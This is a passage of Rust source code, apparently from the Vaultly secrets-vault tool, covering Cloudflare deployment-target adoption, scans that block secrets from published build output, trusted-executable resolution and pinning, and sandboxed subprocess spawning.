        check_config_account(config_path, &account_id).map_err(VaultError::Policy)?;

        let resource_exists = match spec.provider {
            DeploymentProvider::Pages => {
                let path = format!("/pages/projects/{}", path_segment(&spec.project)?);
                let response = self
                    .cloudflare_account_api(vault_name, "GET", &path, None, ctx)
                    .await?;
                match response.status {
                    200..=299 => true,
                    404 => false,
                    status => {
                        return Err(VaultError::CloudflareResponse(format!(
                            "Pages discovery failed: {}",
                            Self::cf_failure_detail(&path, status, &response.data)
                        )));
                    }
                }
            }
            DeploymentProvider::Worker => {
                let (resolved_account, workers) = self.list_workers(vault_name, ctx).await?;
                if resolved_account != account_id {
                    return Err(VaultError::Policy(
                        "Cloudflare account identity changed during target adoption".into(),
                    ));
                }
                workers.iter().any(|worker| worker == &spec.project)
            }
            DeploymentProvider::Netlify => false,
        };
        if !resource_exists && !allow_create {
            return Err(VaultError::Policy(format!(
                "Cloudflare {} '{}' was not found in the selected account",
                match spec.provider {
                    DeploymentProvider::Pages => "Pages project",
                    DeploymentProvider::Worker => "Worker",
                    DeploymentProvider::Netlify => "site",
                },
                spec.project
            )));
        }
        // End-to-end provisioning: with explicit opt-in, a missing resource
        // is registered anyway and created on first deploy (Workers via the
        // repository's `npm run deploy`; D1/R2 via deploy-time bootstrap of
        // the config's own bindings). Account identity is still verified
        // from the vault above, and only the config-derived project name in
        // that account can ever be created — no arbitrary names.
        let provisioning = !resource_exists;
        let config_bytes = fs::read(config_path).map_err(|e| {
            VaultError::Policy(format!(
                "cannot read Wrangler config '{}': {e}",
                config_path.display()
            ))
        })?;
        let config_digest = blake3::hash(&config_bytes).to_hex().to_string();
        let config_path_str = config_path
            .canonicalize()
            .unwrap_or_else(|_| config_path.to_path_buf())
            .to_string_lossy()
            .to_string();
        let pinned_files = pin_package_files(&spec.project_dir).map_err(VaultError::Policy)?;

        let target = DeploymentTarget {
            id: spec.target_id(&account_id),
            provider: spec.provider,
            vault: vault_name.to_string(),
            account_id,
            project: spec.project,
            site_id: None,
            project_dir: spec.project_dir.to_string_lossy().to_string(),
            build_command: spec.build_command,
            output_dir: spec.output_dir,
            branch: None,
            worker_package_deploy: spec.worker_package_deploy,
            compatibility_date: spec.compatibility_date,
            compatibility_flags: spec.compatibility_flags,
            config_path: Some(config_path_str),
            config_digest: Some(config_digest),
            allow_create,
            pinned_files,
            // New registrations leave source maps out until the owner opts in.
            publish_source_maps: Some(false),
            accepted_migrations: Vec::new(),
            created_at: chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Millis, true),
        };
        self.register_adopted_target(target, provisioning, ctx)
    }

    /// Save a target that was read from a project's config, or refresh the
    /// one that is there. See `adopt_deployment_target`.
    fn register_adopted_target(
        &mut self,
        target: DeploymentTarget,
        provisioning: bool,
        ctx: &CallerContext,
    ) -> Result<DeploymentTarget> {
        let allow_create = target.allow_create;
        target.validate().map_err(VaultError::Policy)?;
        // Write-ahead record: no registry change without its audit entry.
        self.audit_required(
            "TARGET_ADOPT_REQUEST",
            &format!(
                "target={} provider={:?} project={} vault={} allow_create={}",
                target.id, target.provider, target.project, target.vault, allow_create
            ),
            ctx,
        )?;

        // Load, check and save inside one store lock (5.15): a concurrent
        // adopt, add or remove can neither be lost nor resurrected.
        let is_agent = Self::is_agent(ctx);
        let existing = self.store.update_deployment_targets(|targets| {
            let Some(index) = targets.iter().position(|existing| existing.id == target.id) else {
                targets.push(target.clone());
                return Ok((None, true));
            };
            let existing = targets[index].clone();
            if !same_target_identity(&existing, &target) {
                return Err(VaultError::Policy(format!(
                    "target '{}' already exists with different deployment metadata; the owner can remove it (`vaultly target remove`) and adopt it again",
                    target.id
                )));
            }
            let mut refreshed = existing.clone();
            refreshed.config_path = target.config_path.clone();
            refreshed.config_digest = target.config_digest.clone();
            refreshed.compatibility_date = target.compatibility_date.clone();
            refreshed.compatibility_flags = target.compatibility_flags.clone();
            refreshed.allow_create = existing.allow_create || allow_create;
            // Only a human re-adoption re-pins package.json/.npmrc/lockfile.
            // An agent re-adoption keeps the existing pins, so drifted files
            // still block credentialed spawns until an owner re-adopts.
            let pins_drifted = !pinned_file_drift(&existing.pinned_files)
                .map_err(VaultError::Policy)?
                .is_empty();
            if !is_agent {
                refreshed.pinned_files = target.pinned_files.clone();
            }
            if refreshed == existing {
                Ok((Some((refreshed, "already_registered", pins_drifted)), false))
            } else {
                targets[index] = refreshed.clone();
                Ok((Some((refreshed, "refreshed", pins_drifted)), true))
            }
        })?;
        if let Some((refreshed, status, pins_drifted)) = existing {
            self.audit(
                "TARGET_ADOPT",
                &format!(
                    "target={} status={} allow_create={} pinned={} pins_drifted={}",
                    target.id,
                    status,
                    refreshed.allow_create,
                    refreshed.pinned_files.len(),
                    pins_drifted && Self::is_agent(ctx)
                ),
                ctx,
            );
            return Ok(refreshed);
        }
        self.audit(
            "TARGET_ADOPT",
            &format!(
                "target={} provider={:?} project={} vault={} provisioning={} allow_create={} pinned={}",
                target.id,
                target.provider,
                target.project,
                target.vault,
                provisioning,
                target.allow_create,
                target.pinned_files.len()
            ),
            ctx,
        );
        Ok(target)
    }

    /// Refuse to publish Pages or Netlify content that contains any value stored in ANY
    /// vault (exact, base64 at any offset, URL, JSON and hex forms): bundler-
    /// inlined `.env` values, source maps of code holding secrets, nested
    /// credential files. Pre-compressed assets (`.gz`, `.br`, gzip by magic
    /// bytes) are decompressed up to [`PAGES_MAX_DECOMPRESSED_BYTES`] and
    /// scanned too; one that exceeds the cap (a decompression bomb) or does
    /// not decode is a refusal, never a skip. Fails closed when the vault set
    /// cannot be read.
    ///
    /// The agent-facing error is fixed and names no file or key (that would
    /// be a membership oracle); the audit line records only counts. A human
    /// caller (the owner) is shown the offending asset paths, and may pass
    /// `allow_secret_in_output` to publish anyway (audited).
    fn reject_published_secrets(
        &mut self,
        target: &DeploymentTarget,
        rules: &[(&'static str, String)],
        files: &[DeployFile],
        worker_js: Option<(&str, &[u8])>,
        options: DeployOptions,
        ctx: &CallerContext,
    ) -> Result<()> {
        let provider = target.provider.as_str();
        let refused = match target.provider {
            DeploymentProvider::Netlify => "Netlify deployment refused",
            _ => "Pages deployment refused",
        };
        let key = self.require_unlocked_copy()?;
        let mut values: Vec<Zeroizing<String>> = Vec::new();
        let vaults = self.store.try_list_vaults().map_err(|_| {
            VaultError::Policy(format!(
                "{refused}: the vault list could not be read for the \
                 pre-publication secret scan"
            ))
        })?;
        for vault in vaults {
            let unreadable = |_| {
                VaultError::Policy(format!(
                    "{refused}: a vault could not be read for the \
                     pre-publication secret scan"
                ))
            };
            let secrets = self.store.get_secrets(&vault, &key).map_err(unreadable)?;
            // A replaced value may still be valid at its provider.
            let old = self
                .store
                .sidecar_values(&vault, &key)
                .map_err(unreadable)?;
            values.extend(old.into_iter().map(Zeroizing::new));
            for (_, value) in secrets {
                if let Value::String(text) = value {
                    values.push(Zeroizing::new(text));
                }
            }
        }
        let refs: Vec<&str> = values.iter().map(|v| v.as_str()).collect();
        let detector = SecretDetector::new(&refs);
        let mut findings: Vec<(String, ScanFinding)> = Vec::new();
        for file in files {
            // Same no-follow, size-capped read the upload uses; the content
            // must still be what the manifest hashed.
            let Some(bytes) = read_regular_file(&file.path, PAGES_MAX_FILE_BYTES)? else {
                continue;
            };
            if pages_asset_hash(&file.relative, &bytes) != file.hash {
                return Err(VaultError::InvalidRequest(format!(
                    "Build output '{}' changed during the pre-publication scan",
                    file.relative
                )));
            }
            if let Some(finding) = scan_published_asset(
                &detector,
                &file.relative,
                &bytes,
                PAGES_MAX_DECOMPRESSED_BYTES,
            ) {
                findings.push((file.relative.clone(), finding));
            }
        }
        if let Some((name, js)) = worker_js {
            if detector.contains(js) {
                findings.push((name.to_string(), ScanFinding::StoredValue));
            }
        }
        for (name, text) in rules {
            if detector.contains(text.as_bytes()) {
                findings.push((name.to_string(), ScanFinding::StoredValue));
            }
        }
        if findings.is_empty() {
            return Ok(());
        }
        let matched = findings
            .iter()
            .filter(|(_, f)| *f == ScanFinding::StoredValue)
            .count();
        let unscannable = findings.len() - matched;
        let human = !Self::is_agent(ctx);
        if human && options.allow_secret_in_output {
            self.audit_required(
                "DEPLOY",
                &format!(
                    "target={} provider={provider} status=override reason=secret_in_output \
                     files={matched} unscannable={unscannable} confirmed_by=owner",
                    target.id
                ),
                ctx,
            )?;
            eprintln!(
                "⚠ Vaultly: publishing '{}' although the pre-publication scan flagged {} asset(s) (owner override):\n{}",
                target.id,
                findings.len(),
                describe_scan_findings(&findings)
            );
            return Ok(());
        }
        self.audit_required(
            "DEPLOY",
            &format!(
                "target={} provider={provider} status=refused reason=secret_in_output \
                 files={matched} unscannable={unscannable}",
                target.id
            ),
            ctx,
        )?;
        let mut message = if matched > 0 {
            format!(
                "{refused}: the build output contains a value stored in a \
                 Vaultly vault. Remove it from the build output (check bundled .env values, \
                 inlined environment variables and source maps) and deploy again."
            )
        } else {
            format!(
                "{refused}: a pre-compressed asset (.gz/.br) in the build \
                 output could not be scanned for stored values (it does not decompress, or \
                 expands beyond the {} MiB scan limit). Remove it or ship it uncompressed.",
                PAGES_MAX_DECOMPRESSED_BYTES / (1024 * 1024)
            )
        };
        if human {
            // Only the owner learns which assets matched: naming them to an
            // agent would confirm which file holds which stored value.
            message.push_str(&format!(
                "\n  Flagged assets (shown to the owner only):\n{}\n  To publish anyway after \
                 review: VAULTLY_HUMAN_MODE=1 vaultly deploy {} --allow-secret-in-output",
                describe_scan_findings(&findings),
                target.id
            ));
        }
        Err(VaultError::Policy(message))
    }

    /// Owner-only: choose whether Pages deployments of target `id` publish
    /// `*.map` source maps. Agents are refused.
    pub fn set_target_source_maps(
        &mut self,
        id: &str,
        publish: bool,
        ctx: &CallerContext,
    ) -> Result<DeploymentTarget> {
        if Self::is_agent(ctx) {
            return Err(VaultError::Policy(
                "Only the owner (human mode) can change whether a target publishes source maps"
                    .into(),
            ));
        }
        self.audited_mutation(
            "TARGET_SOURCE_MAPS",
            &format!("target={id} publish_source_maps={publish}"),
            ctx,
            |engine| {
                engine.store.update_deployment_targets(|targets| {
                    let Some(target) = targets.iter_mut().find(|t| t.id == id) else {
                        return Err(VaultError::Policy(format!(
                            "Deployment target '{id}' was not found"
                        )));
                    };
                    let changed = target.publish_source_maps != Some(publish);
                    target.publish_source_maps = Some(publish);
                    Ok((target.clone(), changed))
                })
            },
        )
    }

    /// Register (or replace) a human-supplied legacy deployment target in one
    /// locked registry transaction, and audit the change. A registry that
    /// fails to load is an error, never silently replaced.
    pub fn add_deployment_target(
        &mut self,
        target: &DeploymentTarget,
        ctx: &CallerContext,
    ) -> Result<()> {
        target.validate().map_err(VaultError::Policy)?;
        self.audit_required(
            "TARGET_ADD_REQUEST",
            &format!(
                "target={} provider={:?} vault={} project={} account={}",
                target.id, target.provider, target.vault, target.project, target.account_id
            ),
            ctx,
        )?;
        let replaced = self.store.update_deployment_targets(|targets| {
            let before = targets.len();
            targets.retain(|existing| existing.id != target.id);
            let replaced = targets.len() != before;
            targets.push(target.clone());
            Ok((replaced, true))
        })?;
        self.audit(
            "TARGET_ADD",
            &format!(
                "target={} provider={:?} vault={} project={} account={} replaced={}",
                target.id,
                target.provider,
                target.vault,
                target.project,
                target.account_id,
                replaced
            ),
            ctx,
        );
        Ok(())
    }

    /// Remove a deployment target in one locked registry transaction, and
    /// audit it. Returns `false` when no target has that id.
    pub fn remove_deployment_target(&mut self, id: &str, ctx: &CallerContext) -> Result<bool> {
        self.audit_required("TARGET_REMOVE_REQUEST", &format!("target={id}"), ctx)?;
        let removed = self.store.update_deployment_targets(|targets| {
            let position = targets.iter().position(|target| target.id == id);
            let removed = position.map(|i| targets.remove(i));
            let changed = removed.is_some();
            Ok((removed, changed))
        })?;
        if let Some(target) = &removed {
            self.audit(
                "TARGET_REMOVE",
                &format!(
                    "target={} provider={:?} vault={} project={} account={}",
                    target.id, target.provider, target.vault, target.project, target.account_id
                ),
                ctx,
            );
        }
        Ok(removed.is_some())
    }

    // ─── Spawn (timeout + output cap) ─────────────────────

    /// Resolve a subprocess executable without trusting an agent-controlled
    /// PATH. In production only fixed system directories (plus an explicitly
    /// configured owner path) are searched. Tests keep the full PATH so they
    /// can inject hermetic fake binaries.
    /// A candidate is trusted only when it is a regular executable file that no
    /// group or other user can replace, and is owned by root or the current
    /// user. Symlinks are followed here; the resolved target must still pass
    /// these checks.
    fn trusted_executable_ok(path: &Path) -> bool {
        #[cfg(unix)]
        {
            use std::os::unix::fs::{MetadataExt, PermissionsExt};
            let Ok(meta) = std::fs::metadata(path) else {
                return false;
            };
            if !meta.is_file() {
                return false;
            }
            let mode = meta.permissions().mode();
            if mode & 0o111 == 0 || mode & 0o022 != 0 {
                return false;
            }
            let uid = meta.uid();
            // SAFETY: geteuid has no preconditions and cannot fail.
            uid == 0 || uid == unsafe { libc::geteuid() }
        }
        #[cfg(not(unix))]
        {
            path.is_file()
        }
    }

    /// Fixed system directories searched for subprocess executables. On
    /// macOS this includes Apple Silicon Homebrew's `/opt/homebrew/bin`,
    /// which passes the same owner and permission checks as Intel
    /// Homebrew's `/usr/local/bin`.
    #[cfg(not(target_os = "macos"))]
    const TRUSTED_SYSTEM_DIRS: &'static [&'static str] = &[
        "/usr/local/sbin",
        "/usr/local/bin",
        "/usr/sbin",
        "/usr/bin",
        "/sbin",
        "/bin",
    ];
    #[cfg(target_os = "macos")]
    const TRUSTED_SYSTEM_DIRS: &'static [&'static str] = &[
        "/usr/local/sbin",
        "/usr/local/bin",
        "/opt/homebrew/bin",
        "/usr/sbin",
        "/usr/bin",
        "/sbin",
        "/bin",
    ];

    /// [`TRUSTED_SYSTEM_DIRS`](Self::TRUSTED_SYSTEM_DIRS) as paths: the
    /// engine's default `trusted_system_dirs`.
    fn default_trusted_system_dirs() -> Vec<PathBuf> {
        Self::TRUSTED_SYSTEM_DIRS
            .iter()
            .map(PathBuf::from)
            .collect()
    }

    /// Production search order: the fixed system directories first, then the
    /// owner's extra directories. The ambient `PATH` is never consulted.
    fn trusted_search_dirs(system: &[PathBuf], extra: &[PathBuf]) -> Vec<PathBuf> {
        system.iter().chain(extra.iter()).cloned().collect()
    }

    /// `PATH` handed to a spawned child: the trusted search directories plus
    /// the resolved program's own directory, so interpreter shebangs such as
    /// `#!/usr/bin/env node` resolve.
    fn trusted_child_path(
        system: &[PathBuf],
        extra: &[PathBuf],
        program: &Path,
    ) -> std::ffi::OsString {
        let mut dirs = Self::trusted_search_dirs(system, extra);
        if let Some(dir) = program.parent() {
            dirs.push(dir.to_path_buf());
        }
        std::env::join_paths(dirs).unwrap_or_else(|_| std::ffi::OsString::from("/usr/bin:/bin"))
    }

    /// The interpreter a `#!/usr/bin/env <name>` line will actually run: the
    /// first `<name>` on the child's PATH, trusted or not. It must pass the
    /// trust check; skipping it to pin a later, trusted copy would check
    /// one binary while the child runs another.
    fn find_env_interpreter(name: &str, dirs: &[PathBuf]) -> Result<PathBuf> {
        let first = dirs
            .iter()
            .map(|dir| dir.join(name))
            .find(|candidate| std::fs::metadata(candidate).is_ok_and(|m| m.is_file()));
        match first {
            Some(path) if Self::trusted_executable_ok(&path) => Ok(path),
            Some(path) => Err(VaultError::CommandSpawn(
                name.to_string(),
                format!(
                    "the first '{name}' on the child PATH, {}, is not trusted (must be owned by root or you and not group/world-writable); the child would run it, so fix its permissions or remove it",
                    path.display()
                ),
            )),
            None => Self::find_trusted_executable(name, dirs),
        }
    }

    fn find_trusted_executable(command: &str, dirs: &[PathBuf]) -> Result<PathBuf> {
        if command.contains('/') || command.contains('\\') {
            let path = PathBuf::from(command);
            return if Self::trusted_executable_ok(&path) {
                Ok(path)
            } else {
                Err(VaultError::CommandSpawn(
                    command.to_string(),
                    "executable not found or not trusted (must be a regular executable owned by root or you, not group/world-writable)".into(),
                ))
            };
        }
        for dir in dirs {
            let candidate = dir.join(command);
            if !Self::trusted_executable_ok(&candidate) {
                continue;
            }
            return Ok(candidate);
        }
        Err(VaultError::CommandSpawn(
            command.to_string(),
            format!(
                "executable '{command}' was not found in the trusted PATH ({}). If it is \
installed elsewhere (for example nvm, volta or fnm), set VAULTLY_TRUSTED_PATH to its \
directory in the environment of the human CLI or of the MCP server process (agent-mode \
CLI runs ignore it); the binary must be owned by root or you and not \
group/world-writable.",
                dirs.iter()
                    .map(|d| d.display().to_string())
                    .collect::<Vec<_>>()
                    .join(":")
            ),
        ))
    }

    /// Production resolution, also used by tests: the fixed system
    /// directories, then `trusted_extra_dirs` (tests inject fake-binary
    /// directories there). The ambient `PATH` is never consulted.
    fn resolve_trusted_executable(&self, command: &str) -> Result<PathBuf> {
        let dirs = Self::trusted_search_dirs(&self.trusted_system_dirs, &self.trusted_extra_dirs);
        Self::find_trusted_executable(command, &dirs)
    }

    /// Directories a spawned child's `PATH` holds (see `spawn`), where a
    /// `#!/usr/bin/env <interpreter>` line is resolved.
    fn child_search_dirs(&self, program: &Path) -> Vec<PathBuf> {
        let mut dirs =
            Self::trusted_search_dirs(&self.trusted_system_dirs, &self.trusted_extra_dirs);
        if let Some(dir) = program.parent() {
            dirs.push(dir.to_path_buf());
        }
        dirs
    }

    /// The programs that receive credentials when `command` is spawned: the
    /// resolved program and its `#!` interpreter (one level), each with the
    /// command name it is pinned under.
    fn credential_executables(&self, command: &str) -> Result<Vec<(String, PathBuf)>> {
        let program = self.resolve_trusted_executable(command)?;
        let label = Path::new(command)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(command)
            .to_string();
        let mut out = vec![(label, program.clone())];
        match crate::exec_pins::shebang_interpreter(&program) {
            Some(crate::exec_pins::Shebang::Command(name)) => {
                let dirs = self.child_search_dirs(&program);
                out.push((name.clone(), Self::find_env_interpreter(&name, &dirs)?));
            }
            Some(crate::exec_pins::Shebang::Path(path)) => {
                let name = path
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("interpreter")
                    .to_string();
                if !Self::trusted_executable_ok(&path) {
                    return Err(VaultError::CommandSpawn(
                        name,
                        format!(
                            "interpreter {} is not trusted (must be a regular executable owned by root or you, not group/world-writable)",
                            path.display()
                        ),
                    ));
                }
                out.push((name, path));
            }
            None => {}
        }
        Ok(out)
    }

    /// Owner only: record the canonical path and SHA-256 of each command's
    /// resolved program and its interpreter in the sealed pin file. Returns
    /// the new pins and the commands that could not be resolved (with the
    /// reason). Other commands' pins are kept.
    pub fn pin_executables(
        &mut self,
        commands: &[String],
        ctx: &CallerContext,
    ) -> Result<crate::exec_pins::PinOutcome> {
        if Self::is_agent(ctx) {
            return Err(VaultError::Policy(
                "Only the owner (human mode) can pin credential-receiving executables".into(),
            ));
        }
        let key = self.require_unlocked_copy()?;
        let now = chrono::Utc::now().to_rfc3339_opts(chrono::SecondsFormat::Secs, true);
        let mut pinned: Vec<crate::exec_pins::ExecutablePin> = Vec::new();
        let mut skipped = Vec::new();
        for command in commands {
            let resolved = self.credential_executables(command).and_then(|list| {
                list.into_iter()
                    .map(|(label, path)| {
                        crate::exec_pins::fingerprint(&path)
                            .map(|(canonical, sha)| (label, canonical, sha))
                    })
                    .collect::<Result<Vec<_>>>()
            });
            match resolved {
                Ok(list) => {
                    for (label, canonical, sha256) in list {
                        pinned.retain(|p| p.command != label);
                        pinned.push(crate::exec_pins::ExecutablePin {
                            command: label,
                            path: canonical.to_string_lossy().to_string(),
                            sha256,
                            pinned_at: now.clone(),
                        });
                    }
                }
                Err(e) => skipped.push((command.clone(), e.to_string())),
            }
        }
        let detail = format!(
            "status=pinned pins=[{}] skipped=[{}]",
            pinned
                .iter()
                .map(|p| format!("{}={} sha256:{}", p.command, p.path, &p.sha256[..16]))
                .collect::<Vec<_>>()
                .join(","),
            skipped
                .iter()
                .map(|(c, _)| c.as_str())
                .collect::<Vec<_>>()
                .join(",")
        );
        // Intent before the sealed pin file changes (1.10).
        self.audited_mutation("EXEC_PIN", &detail, ctx, |engine| {
            if pinned.is_empty() {
                return Ok(());
            }
            let existing = match crate::exec_pins::load(engine.store.dir(), &key)? {
                crate::exec_pins::PinSet::Sealed(pins) => pins,
                // The owner re-pinning replaces an unverifiable file.
                crate::exec_pins::PinSet::Absent | crate::exec_pins::PinSet::Invalid => Vec::new(),
            };
            let merged = crate::exec_pins::merge(existing, pinned.clone());
            crate::exec_pins::save(engine.store.dir(), &key, &merged)
        })?;
        Ok((pinned, skipped))
    }

    /// Compare each command's resolved program (and interpreter) with the
    /// sealed pins: `(command, canonical path, status)`. `Err` when the pin
    /// file's seal does not verify.
    pub fn check_executable_pins(
        &mut self,
        commands: &[String],
    ) -> Result<Vec<(String, String, crate::exec_pins::PinStatus)>> {
        let key = self.require_unlocked_copy()?;
        let pins = match crate::exec_pins::load(self.store.dir(), &key)? {
            crate::exec_pins::PinSet::Absent => Vec::new(),
            crate::exec_pins::PinSet::Sealed(pins) => pins,
            crate::exec_pins::PinSet::Invalid => return Err(Self::invalid_pins_error()),
        };
        let mut out = Vec::new();
        for command in commands {
            for (label, path) in self.credential_executables(command)? {
                let (canonical, sha256) = crate::exec_pins::fingerprint(&path)?;
                let status = crate::exec_pins::check(&pins, &label, &canonical, &sha256);
                out.push((label, canonical.to_string_lossy().to_string(), status));
            }
        }
        Ok(out)
    }

    fn invalid_pins_error() -> VaultError {
        VaultError::Policy(
            "The executable pin file (executable-pins.json) does not verify: it was edited \
without the master key or sealed under an old one. Agents cannot run credential-receiving \
programs until the owner re-pins at a terminal: VAULTLY_HUMAN_MODE=1 vaultly target pin"
                .into(),
        )
    }

    /// Agent callers only: refuse a credential-receiving spawn of `command`
    /// whose resolved program or interpreter differs from the owner's pin.
    /// An unpinned program is allowed with a warning and an audit entry, so
    /// setups from before pinning keep working.
    fn enforce_executable_pins(&mut self, command: &str, ctx: &CallerContext) -> Result<()> {
        if !Self::is_agent(ctx) {
            return Ok(());
        }
        let statuses = match self.check_executable_pins(&[command.to_string()]) {
            Ok(statuses) => statuses,
            Err(e) => {
                self.audit_required(
                    "EXEC_PIN",
                    &format!("status=refused command={command} reason=pins_unverifiable"),
                    ctx,
                )?;
                return Err(e);
            }
        };
        for (label, path, status) in statuses {
            match status {
                crate::exec_pins::PinStatus::Match => {}
                crate::exec_pins::PinStatus::Unpinned => {
                    // The unpinned spawn proceeds only once it is recorded.
                    self.audit_required(
                        "EXEC_PIN",
                        &format!("status=unpinned command={label} path={path}"),
                        ctx,
                    )?;
                    eprintln!(
                        "⚠ Vaultly: '{label}' ({path}) receives credentials but is not pinned; the owner can pin it with: VAULTLY_HUMAN_MODE=1 vaultly target pin"
                    );
                }
                crate::exec_pins::PinStatus::Mismatch {
                    pinned_path,
                    pinned_sha256,
                    path,
                    sha256,
                } => {
                    self.audit_required(
                        "EXEC_PIN",
                        &format!(
                            "status=refused command={label} reason=mismatch pinned={pinned_path} \
                             pinned_sha256={} path={path} sha256={}",
                            &pinned_sha256[..pinned_sha256.len().min(16)],
                            &sha256[..sha256.len().min(16)]
                        ),
                        ctx,
                    )?;
                    return Err(VaultError::Policy(format!(
                        "Credential-receiving executable '{label}' does not match the owner's pin \
(pinned {pinned_path} sha256 {}, now {path} sha256 {}). If the owner upgraded or reinstalled it \
(an npm or node upgrade changes the hash), the owner reviews it and re-pins at a terminal: \
VAULTLY_HUMAN_MODE=1 vaultly target pin",
                        &pinned_sha256[..pinned_sha256.len().min(16)],
                        &sha256[..sha256.len().min(16)]
                    )));
                }
            }
        }
        Ok(())
    }

    async fn spawn(
        &self,
        command: &str,
        args: &[String],
        env: &[(String, String)],
        cwd: Option<&str>,
        timeout_ms: u64,
        stdin_data: Option<&str>,
    ) -> Result<RunResult> {
        let injected_keys: Vec<String> = env.iter().map(|(k, _)| k.clone()).collect();
        let program = self.resolve_trusted_executable(command)?;
        // The child needs its own directory (and any trusted extra dirs) on
        // PATH so interpreter shebangs such as `#!/usr/bin/env node` resolve.
        let mut child = TokioCommand::new(&program);
        child
            .env_clear()
            .kill_on_drop(true)
            .args(args)
            .envs(env.iter().map(|(k, v)| (k, v)))
            .stdin(if stdin_data.is_some() {
                Stdio::piped()
            } else {
                Stdio::null()
            })
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        // Use only the trusted PATH used for resolution above; all other
        // inherited environment variables remain excluded.
        child.env(
            "PATH",
            Self::trusted_child_path(
                &self.trusted_system_dirs,
                &self.trusted_extra_dirs,
                &program,
            ),
        );
        if let Some(dir) = cwd {
            child.current_dir(dir);
        }

        #[cfg(unix)]
        child.process_group(0);
        // Backstop for a parent killed outright (SIGKILL): the kernel sends
        // the direct child SIGKILL when this process dies. Descendants still
        // rely on the process-group kill.
        #[cfg(target_os = "linux")]
        {
            // SAFETY: getpid is async-signal-safe and called in the parent.
            let parent = unsafe { libc::getpid() };
            // SAFETY: the closure runs between fork and exec and only calls
            // async-signal-safe functions (prctl, getppid, _exit).
            unsafe {
                child.pre_exec(move || {
                    if libc::prctl(libc::PR_SET_PDEATHSIG, libc::SIGKILL) != 0 {
                        return Err(std::io::Error::last_os_error());
                    }
                    // The parent may have died before prctl took effect.
                    if libc::getppid() != parent {
                        libc::_exit(1);
                    }
                    Ok(())
                });
            }
        }

        let mut child = child
            .spawn()
            .map_err(|e| VaultError::CommandSpawn(command.to_string(), e.to_string()))?;
        #[cfg(unix)]
        let group = CommandGroup::new(child.id().unwrap_or(0) as i32);
        if let (Some(data), Some(mut stdin)) = (stdin_data, child.stdin.take()) {
            stdin
                .write_all(data.as_bytes())
                .await
                .map_err(|e| VaultError::CommandSpawn(command.to_string(), e.to_string()))?;
        }
        let mut stdout = child.stdout.take().ok_or_else(|| {
            VaultError::CommandSpawn(command.to_string(), "stdout pipe missing".into())
        })?;
        let mut stderr = child.stderr.take().ok_or_else(|| {
            VaultError::CommandSpawn(command.to_string(), "stderr pipe missing".into())
        })?;

        // Read both streams in parallel so a chatty stderr can't deadlock
        // stdout. Readers append into shared buffers, so output captured
        // before a reader is abandoned is never lost.
        let out_capture = SharedCapture::default();
        let err_capture = SharedCapture::default();
        let mut out_task = {
            let capture = out_capture.clone();
            tokio::spawn(async move { read_capped(&mut stdout, &capture).await })
        };
        let mut err_task = {
            let capture = err_capture.clone();
            tokio::spawn(async move { read_capped(&mut stderr, &capture).await })
        };

        let status = tokio::select! {
            status = child.wait() => status,
            _ = tokio::time::sleep(Duration::from_millis(timeout_ms)) => {
                #[cfg(unix)]
                drop(group);
                let _ = child.kill().await;
                let _ = child.wait().await;
                let out = finish_output(&mut out_task, &out_capture).await;
                let err = finish_output(&mut err_task, &err_capture).await;
                let stderr = format!(
                    "{}\n⏱ Command timed out after {}s and was killed.\n",
                    fmt_buf(err),
                    timeout_ms / 1000
                );
                return Ok(RunResult {
                    stdout: fmt_buf(out),
                    stderr,
                    code: 124,
                    secrets_injected: injected_keys,
                    scrubbed: false,
                });
            }
        };

        #[cfg(unix)]
        drop(group);
        let out = finish_output(&mut out_task, &out_capture).await;
        let err = finish_output(&mut err_task, &err_capture).await;

        Ok(RunResult {
            stdout: fmt_buf(out),
            stderr: fmt_buf(err),
            code: status.ok().and_then(|s| s.code()).unwrap_or(1),
            secrets_injected: injected_keys,
            scrubbed: false,
        })
    }

    // ─── Cloudflare API ───────────────────────────────────

    fn build_cf_headers(
        vault_name: &str,
        secrets: &Map<String, Value>,
    ) -> Result<reqwest::header::HeaderMap> {
        // Keep authentication separate from the request body type. JSON
        // requests set their own content type through `.json(...)`, while
        // Pages deployments require reqwest's multipart boundary.
        let mut headers = reqwest::header::HeaderMap::new();
        let token = secrets.get("CLOUDFLARE_API_TOKEN").and_then(|v| v.as_str());
        let email = secrets.get("CLOUDFLARE_EMAIL").and_then(|v| v.as_str());
        let api_key = secrets.get("CLOUDFLARE_API_KEY").and_then(|v| v.as_str());

        if let Some(token) = token {
            headers.insert(
                reqwest::header::AUTHORIZATION,
                reqwest::header::HeaderValue::from_str(&format!("Bearer {}", token))
                    .map_err(|_| Self::invalid_header_credential(vault_name))?,
            );
            return Ok(headers);
        }
        if let (Some(email), Some(api_key)) = (email, api_key) {
            headers.insert(
                "X-Auth-Email",
                reqwest::header::HeaderValue::from_str(email)
                    .map_err(|_| Self::invalid_header_credential(vault_name))?,
            );
            headers.insert(
                "X-Auth-Key",
                reqwest::header::HeaderValue::from_str(api_key)
                    .map_err(|_| Self::invalid_header_credential(vault_name))?,
            );
            return Ok(headers);
        }

        // Name only the Cloudflare credential keys present: listing every
        // key would disclose unrelated key names of the vault.
        let found: Vec<String> = [
            "CLOUDFLARE_API_TOKEN",
            "CLOUDFLARE_EMAIL",
            "CLOUDFLARE_API_KEY",
            "CLOUDFLARE_ACCOUNT_ID",
        ]
        .iter()
        .filter(|k| secrets.contains_key(**k))
        .map(|k| k.to_string())
        .collect();
        let found = if found.is_empty() {
            "(empty)".to_string()
        } else {
            found.join(", ")
        };
        let hint = if token.is_none() && email.is_none() {
            "Need CLOUDFLARE_API_TOKEN".to_string()
        } else if token.is_none() {
            "Need CLOUDFLARE_API_KEY (email present but key missing)".to_string()
        } else {
            "Need CLOUDFLARE_EMAIL (key present but email missing)".to_string()
        };
        Err(VaultError::CloudflareCredentials(
            vault_name.to_string(),
            format!("{} Found: {}", hint, found),
        ))
    }

    fn invalid_header_credential(vault_name: &str) -> VaultError {
        VaultError::CloudflareCredentials(
            vault_name.to_string(),
            "a stored credential contains characters that are not valid in an HTTP header".into(),
        )
    }

    fn cf_secret_values(secrets: &Map<String, Value>) -> Vec<&str> {
        [
            "CLOUDFLARE_API_TOKEN",
            "CLOUDFLARE_EMAIL",
            "CLOUDFLARE_API_KEY",
        ]
        .iter()
        .filter_map(|k| secrets.get(*k).and_then(|v| v.as_str()))
        .collect()
    }

    /// One authorized Cloudflare API call. Charges `cf_api`; a mutating
    /// method (anything but GET/HEAD) also needs `cf_write`, which the
